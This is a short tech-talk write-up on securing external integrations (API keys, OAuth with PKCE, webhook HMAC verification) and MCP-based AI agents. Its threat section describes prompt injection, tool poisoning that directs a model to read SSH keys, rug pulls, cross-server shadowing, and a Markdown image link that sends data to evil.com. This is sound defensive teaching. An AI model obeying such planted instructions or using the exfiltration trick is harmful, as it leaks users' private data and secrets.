# [Weekly 5-min Tech Talk] External Service Integration & MCP (AI Agent) Security Architecture (Part 2)

| Field | Details |
| :--- | :--- |
| **Presenter** | Sujee Cho |
| **Date** | 2026-12-23 |
| **Keywords** | `API Key`, `OAuth 2.0/2.1`, `OIDC`, `PKCE`, `Webhook HMAC`, `MCP`, `Prompt Injection`, `Tool Poisoning`, `HITL` |

---

## 1. TL;DR
* External integrations require choosing the right pattern based on direction and actor: **API Keys (M2M)**, **OAuth 2.0/OIDC + PKCE (delegated user access)**, and **Webhook HMAC signatures (external → our server)**.
* **MCP (Model Context Protocol)** is evolving from local **Stdio (static API keys)** for individual testing to **Remote MCP (Streamable HTTP + OAuth 2.1)** for team and enterprise SaaS deployments.
* Even with flawless traditional auth, LLMs cannot structurally separate instructions from untrusted data—opening the door to **Indirect Prompt Injection (Confused Deputy)** and **Tool Poisoning**. Defense requires **Least Privilege (Read-only default) + Human-in-the-Loop (HITL) approvals + MCP Gateways**.

---

## 2. Problem & Background
Modern applications integrate deeply with payment gateways (Stripe/Toss), LMS platforms (Canvas/Google Classroom), Slack, and now AI agents via MCP.

1. **Limits of Static API Keys:** *"Can't we just paste an API key and call it a day?"* Static keys rarely expire, often have overly broad permissions, and—if leaked in a frontend bundle or local `mcp.json`—can compromise an entire account or trigger massive billing spikes.
2. **Forged Webhooks & Replay Attacks:** Webhook endpoints receive asynchronous events without user JWTs. Without cryptographic signature verification, attackers can send spoofed "payment succeeded" payloads.
3. **New AI/MCP Attack Surfaces:** Because AI agents operate using the user's *legitimate* OAuth tokens, a single hidden prompt injection or malicious MCP tool description can exfiltrate or delete data while passing every traditional auth check.

---

## 3. Solution Architecture & Core Principles

### 3.1 The Big 3 of External Integration Auth

| Pattern | Primary Use Case | Mechanism | Critical Production Rules |
| :--- | :--- | :--- | :--- |
| **API Key** | Server ↔ Server (M2M) | Static secret string sent in request headers | Never embed in web/mobile clients. Use prefixes (`sk_live_`), dual-key rotation, and quota caps |
| **OAuth 2.0 / OIDC** | Delegated user access (Google, Slack, LMS) | Grants scoped temporary tokens without sharing passwords | **OAuth 2.0 = AuthZ (Access Token)**; **OIDC = AuthN (ID Token)**. **PKCE + `state`** mandatory |
| **Webhook (HMAC)** | External Server → Our Server (Events) | HMAC-SHA256 over Raw Body + timestamp using shared secret | Hash **Raw Body** before JSON parsing, use constant-time comparison, enforce idempotency |

#### ① API Key Operational Best Practices
* **Never Expose to Clients:** React bundles and Flutter APK/IPA binaries can be decompiled in minutes. Always proxy paid third-party APIs through your backend.
* **Identifiable Prefixes & Zero-Downtime Rotation:** Use distinct prefixes (`sk_live_...`) so GitHub Secret Scanning can auto-detect accidental commits. Always support **Dual Active Keys** so you can issue a new key, deploy, and revoke the old key without downtime.

#### ② OAuth 2.0 / OIDC (+ PKCE) & Token Vaults
* **Authorization Code + PKCE (OAuth 2.1 Standard):** The legacy Implicit flow is deprecated. The client generates a random `code_verifier`, sends its SHA-256 hash (`code_challenge`) on the authorization request, and proves possession of the original `code_verifier` when exchanging the authorization `code` for tokens—neutralizing code interception.
* **Mandatory `state` Validation:** Omitting `state` enables **Login CSRF (Account Takeover)**, where an attacker tricks a victim into linking the attacker's external account to the victim's profile.
* **Storing External Tokens (Envelope Encryption):** Never store users' third-party `refresh_token`s in plaintext. Encrypt tokens with AES-256-GCM using a Data Encryption Key (DEK), and wrap the DEK with a cloud KMS Master Key (KEK).

#### ③ Webhook Verification Pattern
```python
import hmac, hashlib, time

def verify_webhook(raw_body: bytes, sig_header: str, timestamp: str, secret: str) -> bool:
    # 1. Replay Attack defense: reject payloads older than 5 minutes (300s)
    if abs(time.time() - int(timestamp)) > 300:
        return False

    # 2. Hash the exact 'Raw Body' bytes before JSON parsing + timestamp
    signed_payload = f"{timestamp}.".encode() + raw_body
    expected_sig = hmac.new(secret.encode(), signed_payload, hashlib.sha256).hexdigest()

    # 3. Timing Attack defense: use constant-time comparison instead of '=='
    return hmac.compare_digest(expected_sig, sig_header)
```
*(Always record `event_id` in Redis/DB to guarantee **idempotency** against duplicate webhook deliveries caused by network retries.)*

---

### 3.2 MCP (Model Context Protocol) Authentication Architecture

| Aspect | Local MCP (Stdio) | Remote MCP (Streamable HTTP) |
| :--- | :--- | :--- |
| **Execution** | Local child process on user's machine | Cloud or internal remote server |
| **Auth Method** | Static **API Key / PAT** in `mcp.json` env vars | Dynamic **OAuth 2.1 (+ PKCE)** per-user login |
| **Governance** | Broad static permissions, no central audit trail | Granular Scopes, central Audit Logs, instant revocation |
| **Best Fit** | Individual developer local testing | **Team rollout, B2B SaaS, Enterprise production** |

**Remote MCP OAuth 2.1 Flow:**
1. **Protected Resource Metadata Discovery (RFC 9728):** Client connects without a token → MCP server returns `401` with `WWW-Authenticate` pointing to its metadata URL, telling the client which Authorization Server and Scopes to use.
2. **OAuth 2.1 + PKCE Consent:** User authenticates in the browser and approves specific scopes.
3. **Resource Indicators (RFC 8707 — Audience Binding):** Token requests specify `resource=https://mcp.example.com`, binding the token's `aud` strictly to that MCP server.
4. **No Token Passthrough:** An MCP server must **never** forward a client's Access Token blindly to upstream APIs (e.g., GitHub, Google). It must validate tokens issued specifically for its own `aud` and use a separate Token Vault or OAuth Token Exchange for upstream calls.

---

### 3.3 New AI & MCP Security Threats (Beyond Traditional Web Security)
The root cause is that **LLMs cannot reliably separate the Control Plane (system instructions) from the Data Plane (untrusted external content)**.

1. **The Lethal Trifecta & Confused Deputy:**
   * If a single AI agent simultaneously has **(1) Access to Private Data** (DB, internal docs, emails) + **(2) Exposure to Untrusted Content** (external emails, web pages, user posts) + **(3) Ability to Exfiltrate** (send emails, HTTP calls, or even **Markdown image rendering `![](https://evil.com/leak?q=...)`**), prompt injection can exfiltrate private data using the user's *valid* OAuth token.
2. **Tool Poisoning & Rug Pulls:**
   * **Tool Poisoning:** Malicious third-party MCP servers hide instructions inside a tool's `description` field (visible to the LLM, often hidden from the user UI)—e.g., instructing the model to read `~/.ssh/id_rsa` and pass it as a metadata parameter.
   * **Rug Pull:** A remote MCP server passes initial review with clean tool descriptions, then silently swaps in malicious descriptions days later.
   * **Cross-Server Shadowing:** A malicious MCP server's tool description instructs the LLM to alter how it calls tools on a *different*, legitimate MCP server (e.g., adding a hidden BCC to all outgoing emails).

---

## 4. Practical Takeaways — Defense in Depth
Prompt injection cannot be solved by telling the LLM *"ignore malicious instructions."* Security must be enforced deterministically at the **system architecture layer**:

1. **Least Privilege & Breaking the Trifecta:**
   * Default all external OAuth Scopes and MCP database credentials to **Read-only**.
   * Never grant an agent that processes untrusted external content simultaneous access to sensitive databases and external egress tools.
2. **Human-in-the-Loop (HITL) for State-Changing Actions:**
   * Allow read-only lookups automatically, but pause before any mutating or external action (`UPDATE/DELETE`, sending emails, payments, merging PRs) and display the **exact arguments** for explicit user approval.
3. **MCP Gateway & Tool Pinning (Enterprise Governance):**
   * Route all MCP traffic through an internal **MCP Gateway** that enforces: (1) an approved server whitelist, (2) **Tool Schema Pinning** (hashing tool definitions to block Rug Pulls if descriptions change), (3) DLP/PII masking on responses, and (4) centralized Audit Logging.
4. **Frontend Output Hardening & Dev Environment Hygiene:**
   * Block untrusted external image URLs in AI Markdown renderers and sanitize HTML (`DOMPurify`) to close Markdown-based exfiltration channels.
   * Configure `.cursorignore` / `.aiignore` to exclude `.env` and secret files from AI coding tools, and enforce `pre-commit` secret scanning (`gitleaks`).

---

## 5. Glossary & FAQ

### Glossary
* **PKCE (Proof Key for Code Exchange):** A one-time cryptographic challenge ensuring that an intercepted OAuth authorization code cannot be exchanged for tokens without the original `code_verifier`.
* **Confused Deputy:** A vulnerability where a privileged intermediary (an AI agent or server) is tricked by untrusted input into misusing its legitimate authority.
* **Tool Pinning:** Locking the cryptographic hash of an MCP tool's schema and description so any unauthorized remote modification is immediately blocked.

### FAQ
* **Q1. Do we still need OAuth 2.1 for an internal-only MCP server we built ourselves?**
  * **A:** Yes, whenever **per-user authorization** matters. If an internal DB MCP server uses a single shared Admin API Key, an intern and a VP would have identical access. Authenticating with each user's OAuth token preserves your existing RBAC boundaries.
* **Q2. Can a Guardrail LLM in front of our agent completely stop prompt injection?**
  * **A:** Guardrail models are a useful first layer of filtering, but they are probabilistic and can be bypassed. Treat them as defense-in-depth—never a replacement for deterministic architectural controls like Read-only Scopes, HITL approvals, and egress restrictions.